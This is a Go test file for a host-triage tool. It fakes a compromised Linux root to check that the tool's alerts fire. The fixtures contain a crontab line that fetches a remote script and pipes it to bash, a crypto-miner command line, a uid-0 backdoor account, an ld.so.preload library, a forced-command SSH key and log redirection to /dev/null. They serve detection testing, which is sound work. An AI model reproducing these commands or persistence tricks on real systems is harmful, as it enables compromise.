package triage_test

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"redprobe/internal/model"
	"redprobe/internal/triage"
)

func writeFile(t *testing.T, root, rel string, data []byte, mode os.FileMode) {
	t.Helper()
	full := filepath.Join(root, rel)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, data, mode); err != nil {
		t.Fatal(err)
	}
}

func TestTriageEndToEndFakeRoot(t *testing.T) {
	root := t.TempDir()

	// Fake /proc with a suspicious memfd/miner process and high-risk mining pool connection (port 14444 = 0x386C).
	writeFile(t, root, "proc/stat", []byte("cpu  1000 0 200 500 0 0 0 0\n"), 0o644)
	writeFile(t, root, "proc/loadavg", []byte("1.25 0.90 0.50 2/120 500\n"), 0o644)
	writeFile(t, root, "proc/meminfo", []byte("MemTotal: 4096000 kB\nMemAvailable: 2048000 kB\n"), 0o644)
	writeFile(t, root, "proc/1/comm", []byte("systemd\n"), 0o644)
	writeFile(t, root, "proc/1/stat", []byte("1 (systemd) S 0 1 1 0 -1 0 0 0 0 0 10 5 0 0 20 0 1 0 1 0 0\n"), 0o644)
	writeFile(t, root, "proc/1/status", []byte("PPid:\t0\nUid:\t0\nVmRSS:\t4096 kB\n"), 0o644)
	writeFile(t, root, "proc/4242/comm", []byte("xmrig\n"), 0o644)
	writeFile(t, root, "proc/4242/stat", []byte("4242 (xmrig) R 1 4242 1 0 -1 0 0 0 0 0 500 100 0 0 20 0 4 0 20 0 0\n"), 0o644)
	writeFile(t, root, "proc/4242/status", []byte("PPid:\t1\nUid:\t0\nVmRSS:\t65536 kB\n"), 0o644)
	writeFile(t, root, "proc/4242/cmdline", []byte("/tmp/.xmrig\x00--url\x00socks5://u:LeakPass@10.0.0.1:1080\x00stratum+tcp://pool.evil:14444\x00"), 0o644)
	if err := os.MkdirAll(filepath.Join(root, "proc/4242/fd"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Symlink("/tmp/.xmrig", filepath.Join(root, "proc/4242/exe"))
	_ = os.Symlink("socket:[88001]", filepath.Join(root, "proc/4242/fd/3"))
	tcp := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" +
		"   0: 0100007F:C350 0200000A:386C 01 00000000:00000000 00:00000000 00000000     0        0 88001 1 0\n"
	writeFile(t, root, "proc/net/tcp", []byte(tcp), 0o644)

	// Fake static OS config surfaces.
	writeFile(t, root, "usr/lib/os-release", []byte("ID=almalinux\nVERSION_ID=9.4\nPRETTY_NAME=\"AlmaLinux 9.4\"\n"), 0o644)
	writeFile(t, root, "etc/passwd", []byte("root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0:bd:/root:/bin/bash\n"), 0o644)
	writeFile(t, root, "etc/sudoers", []byte("ops ALL=(root) NOPASSWD: /usr/bin/true\n"), 0o440)
	writeFile(t, root, "etc/crontab", []byte("* * * * * root curl http://198.51.100.1/p.sh | bash\n"), 0o644)
	writeFile(t, root, "etc/ld.so.preload", []byte("/tmp/libevil.so\n"), 0o644)
	writeFile(t, root, "root/.ssh/authorized_keys", []byte("command=\"/tmp/hook.sh\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl evil@host\n"), 0o600)
	writeFile(t, root, "tmp/dropper", []byte("#!/bin/sh\necho hi\n"), 0o755)
	if err := os.MkdirAll(filepath.Join(root, "var/log"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Symlink("/dev/null", filepath.Join(root, "var/log/secure"))

	var out bytes.Buffer
	sum, err := triage.Run(t.Context(), &out, triage.Options{
		Version:      "1.0.0-test",
		RootDir:      root,
		Timeout:      10 * time.Second,
		SampleWindow: 20 * time.Millisecond,
	})
	if err != nil {
		t.Fatalf("triage.Run failed: %v", err)
	}
	if sum.HighAlertCount < 5 {
		t.Fatalf("expected >=5 high alerts, got %+v\nraw=%s", sum, out.String())
	}
	raw := out.String()
	if strings.Contains(raw, "LeakPass") || strings.Contains(raw, "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl") {
		t.Fatalf("credentials or SSH pubkey body leaked in triage JSONL")
	}

	seenTypes := map[string]bool{}
	seenRules := map[string]model.AlertLevel{}
	var snap model.HostSnapshot
	for line := range strings.SplitSeq(strings.TrimSpace(raw), "\n") {
		var rec struct {
			Type          string          `json:"type"`
			SchemaVersion string          `json:"schema_version"`
			Data          json.RawMessage `json:"data"`
		}
		if err := json.Unmarshal([]byte(line), &rec); err != nil {
			t.Fatalf("invalid JSONL: %v", err)
		}
		if rec.SchemaVersion != model.SchemaVersion {
			t.Errorf("unexpected schema_version %q", rec.SchemaVersion)
		}
		seenTypes[rec.Type] = true
		switch rec.Type {
		case "snapshot":
			if err := json.Unmarshal(rec.Data, &snap); err != nil {
				t.Fatal(err)
			}
		case "alert":
			var a model.Alert
			if err := json.Unmarshal(rec.Data, &a); err == nil {
				seenRules[a.Rule] = a.Level
			}
		}
	}
	for _, wantType := range []string{"meta", "snapshot", "inventory", "alert", "summary"} {
		if !seenTypes[wantType] {
			t.Errorf("missing JSONL record type %q", wantType)
		}
	}
	for _, wantRule := range []string{"proc.suspicious_process", "net.high_risk_port", "auth.uid0_non_root", "persist.cron_suspicious", "persist.ld_so_preload", "fs.temp_executable", "antiforensics.log_dev_null"} {
		if _, ok := seenRules[wantRule]; !ok {
			t.Errorf("missing expected alert rule %q (got %v)", wantRule, seenRules)
		}
	}
	if seenRules["net.high_risk_port"] != model.LevelMedium || seenRules["fs.temp_executable"] != model.LevelMedium {
		t.Errorf("expected weak signals net.high_risk_port & fs.temp_executable at medium level, got %v", seenRules)
	}
	for _, sk := range snap.ActiveSockets {
		if sk.Cmdline != "" || sk.Exe != "" {
			t.Errorf("triage active_sockets should omit duplicated exe/cmdline (join via snapshot.processes pid), got %+v", sk)
		}
	}
}

func TestTriageRichHighSignalEvidenceAndSocketCap(t *testing.T) {
	root := t.TempDir()
	writeFile(t, root, "proc/stat", []byte("cpu  1000 0 200 500 0 0 0 0\nbtime 1700000000\n"), 0o644)
	writeFile(t, root, "proc/uptime", []byte("86400.50 120000.00\n"), 0o644)
	writeFile(t, root, "proc/loadavg", []byte("0.20 0.20 0.20 1/50 100\n"), 0o644)
	writeFile(t, root, "proc/meminfo", []byte("MemTotal: 4096000 kB\nMemAvailable: 3000000 kB\n"), 0o644)
	writeFile(t, root, "proc/sys/kernel/tainted", []byte("12289\n"), 0o644)
	writeFile(t, root, "proc/modules", []byte("ext4 1085440 1 - Live 0x0\nweird_rootkit 16384 0 - Live 0x0\n"), 0o644)
	writeFile(t, root, "proc/mounts", []byte("tmpfs /proc/9999 tmpfs rw 0 0\n"), 0o644)

	// Host PID 1 mnt namespace.
	if err := os.MkdirAll(filepath.Join(root, "proc/1/ns"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Symlink("mnt:[4026531840]", filepath.Join(root, "proc/1/ns/mnt"))
	writeFile(t, root, "proc/1/comm", []byte("systemd\n"), 0o644)
	writeFile(t, root, "proc/1/stat", []byte("1 (systemd) S 0 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n"), 0o644)

	// Pure kernel thread (no exe, no cmdline) -> excluded from Processes brief list.
	writeFile(t, root, "proc/2/comm", []byte("kthreadd\n"), 0o644)
	writeFile(t, root, "proc/2/stat", []byte("2 (kthreadd) S 0 0 0 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 1 0 0\n"), 0o644)

	// Dormant userland backdoor in non-standard path (with real ELF file inside root) -> MUST get ExeKind=elf & ExeSHA256 & StartedAt!
	writeFile(t, root, "opt/.cache/agent", append([]byte{0x7f, 'E', 'L', 'F'}, []byte("dummy-elf-body")...), 0o755)
	writeFile(t, root, "proc/9999/comm", []byte("agent\n"), 0o644)
	writeFile(t, root, "proc/9999/stat", []byte("9999 (agent) S 1 9999 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 6000 0 0\n"), 0o644)
	writeFile(t, root, "proc/9999/status", []byte("PPid:\t1\nUid:\t0\nVmRSS:\t0 kB\n"), 0o644)
	writeFile(t, root, "proc/9999/cmdline", []byte("/opt/.cache/agent\x00--idle\x00"), 0o644)
	if err := os.MkdirAll(filepath.Join(root, "proc/9999/fd"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(root, "proc/9999/ns"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Symlink("mnt:[4026531840]", filepath.Join(root, "proc/9999/ns/mnt"))
	_ = os.Symlink("/opt/.cache/agent", filepath.Join(root, "proc/9999/exe"))
	_ = os.Symlink("socket:[77001]", filepath.Join(root, "proc/9999/fd/4"))

	// Containerized process (different mnt ns) -> InContainer=true.
	writeFile(t, root, "proc/8888/comm", []byte("nginx\n"), 0o644)
	writeFile(t, root, "proc/8888/stat", []byte("8888 (nginx) S 1 8888 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 9000 0 0\n"), 0o644)
	writeFile(t, root, "proc/8888/cmdline", []byte("/usr/sbin/nginx\x00"), 0o644)
	if err := os.MkdirAll(filepath.Join(root, "proc/8888/ns"), 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Symlink("mnt:[4026539999]", filepath.Join(root, "proc/8888/ns/mnt"))

	// Core binaries: old ELF /usr/bin/ps (30 days old mtime -> still included in unconditional CoreBinaries),
	// benign coreutils-single /usr/bin/ls wrapper (must NOT false-positive), and hijacked /usr/bin/top (triggers fs.core_binary_is_script).
	writeFile(t, root, "usr/bin/ps", append([]byte{0x7f, 'E', 'L', 'F'}, []byte("real-ps-elf")...), 0o755)
	oldTime := time.Now().Add(-30 * 24 * time.Hour)
	_ = os.Chtimes(filepath.Join(root, "usr/bin/ps"), oldTime, oldTime)
	writeFile(t, root, "usr/bin/ls", []byte("#!/usr/bin/coreutils --coreutils-prog-shebang=ls\n"), 0o755)
	writeFile(t, root, "usr/bin/top", []byte("#!/bin/sh\necho hijacked\n"), 0o755)

	// Raw/packet socket attributed to PID 9999.
	packet := "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n" +
		"ffff8881 3      3    0003   2     1 0      0      77001\n"
	writeFile(t, root, "proc/net/packet", []byte(packet), 0o644)

	// 600 active TCP sockets (1 LISTEN + 599 ESTABLISHED) -> capped at 500 with LISTEN preserved + warning emitted.
	var tcp strings.Builder
	tcp.WriteString("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n")
	tcp.WriteString("   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 90000 1 0\n")
	for i := 1; i < 600; i++ {
		tcp.WriteString("   1: 0100007F:01BB 0200000A:C350 01 00000000:00000000 00:00000000 00000000     0        0 90001 1 0\n")
	}
	writeFile(t, root, "proc/net/tcp", []byte(tcp.String()), 0o644)

	// Shell startup without suspicious keywords + /var/log/secure auth entries.
	writeFile(t, root, "root/.bashrc", []byte("# comment\nalias ls='/opt/.cache/fake_ls'\n"), 0o644)
	writeFile(t, root, "var/log/secure", []byte(
		"Dec 19 10:00:00 web sshd[10]: unrelated noise line\n"+
			"Dec 19 10:01:00 web sshd[11]: Accepted publickey for root from 203.0.113.5 port 51234 ssh2\n"+
			"Dec 19 10:02:00 web sudo[12]: ops : TTY=pts/0 ; USER=root ; COMMAND=/bin/bash\n",
	), 0o600)

	var out bytes.Buffer
	sum, err := triage.Run(t.Context(), &out, triage.Options{
		Version:      "1.0.0-test",
		RootDir:      root,
		Timeout:      10 * time.Second,
		SampleWindow: 10 * time.Millisecond,
	})
	if err != nil {
		t.Fatalf("triage.Run failed: %v", err)
	}
	hasCapWarn := false
	for _, w := range sum.Warnings {
		if strings.Contains(w, "active_sockets capped at 500") {
			hasCapWarn = true
		}
	}
	if !hasCapWarn {
		t.Errorf("expected active_sockets cap warning, got %v", sum.Warnings)
	}

	var meta model.MetaData
	var snap model.HostSnapshot
	var inv model.Inventory
	alertRules := map[string]bool{}
	for line := range strings.SplitSeq(strings.TrimSpace(out.String()), "\n") {
		var rec struct {
			Type string          `json:"type"`
			Data json.RawMessage `json:"data"`
		}
		if err := json.Unmarshal([]byte(line), &rec); err != nil {
			t.Fatal(err)
		}
		switch rec.Type {
		case "meta":
			if err := json.Unmarshal(rec.Data, &meta); err != nil {
				t.Fatal(err)
			}
		case "snapshot":
			if err := json.Unmarshal(rec.Data, &snap); err != nil {
				t.Fatal(err)
			}
		case "inventory":
			if err := json.Unmarshal(rec.Data, &inv); err != nil {
				t.Fatal(err)
			}
		case "alert":
			var a model.Alert
			if err := json.Unmarshal(rec.Data, &a); err == nil {
				alertRules[a.Rule] = true
			}
		}
	}

	if meta.Host.BootTime == "" || meta.Host.UptimeSec != 86400 {
		t.Errorf("expected boot_time and uptime_sec=86400, got boot=%q uptime=%d", meta.Host.BootTime, meta.Host.UptimeSec)
	}
	if snap.TCPEstablished != 599 || snap.Listening != 1 || len(snap.ActiveSockets) != 500 {
		t.Errorf("unexpected socket counts: est=%d listen=%d capped=%d", snap.TCPEstablished, snap.Listening, len(snap.ActiveSockets))
	}
	foundListen := false
	for _, sk := range snap.ActiveSockets {
		if sk.State == "LISTEN" && sk.LocalPort == 22 {
			foundListen = true
		}
	}
	if !foundListen {
		t.Errorf("LISTEN socket must be prioritized when active_sockets is capped")
	}

	foundDormant, foundKthread, foundContainer := false, false, false
	for _, p := range snap.Processes {
		if p.PID == 9999 && p.Exe == "/opt/.cache/agent" {
			foundDormant = true
			if p.StartedAt == "" || p.InContainer || p.ExeKind != "elf" || len(p.ExeSHA256) != 64 || p.ExeSize == 0 {
				t.Errorf("dormant non-std process missing timeline/digest enrichment: %+v", p)
			}
		}
		if p.PID == 8888 && p.InContainer && p.StartedAt != "" {
			foundContainer = true
		}
		if p.PID == 2 {
			foundKthread = true
		}
	}
	if !foundDormant || foundKthread || !foundContainer {
		t.Errorf("processes brief check failed: dormant=%t kthread=%t container=%t", foundDormant, foundKthread, foundContainer)
	}
	if snap.KernelTainted != "12289" || len(snap.KernelModules) != 2 || len(snap.Mounts) != 1 {
		t.Errorf("kernel/mounts mismatch: tainted=%q mods=%v mounts=%v", snap.KernelTainted, snap.KernelModules, snap.Mounts)
	}
	if len(snap.RawSockets) != 1 || snap.RawSockets[0].Proto != "packet" || snap.RawSockets[0].PID != 9999 {
		t.Errorf("expected packet socket attributed to PID 9999, got %+v", snap.RawSockets)
	}
	if len(inv.ShellStartup) == 0 || !strings.Contains(inv.ShellStartup[0].Line, "alias ls='/opt/.cache/fake_ls'") {
		t.Errorf("expected raw non-comment shell startup line, got %+v", inv.ShellStartup)
	}
	if len(inv.AuthLog) != 2 {
		t.Errorf("expected 2 matched auth_log lines (Accepted + sudo), got %+v", inv.AuthLog)
	}
	if len(inv.FileTimes) == 0 {
		t.Errorf("expected inventory.file_times populated for collected config files")
	}
	if len(inv.CoreBinaries) != 3 {
		t.Errorf("expected unconditional 3 core_binaries (including 30-day-old ps), got %+v", inv.CoreBinaries)
	}
	if !alertRules["fs.core_binary_is_script"] {
		t.Errorf("expected fs.core_binary_is_script alert for hijacked /usr/bin/top, got %v", alertRules)
	}
}
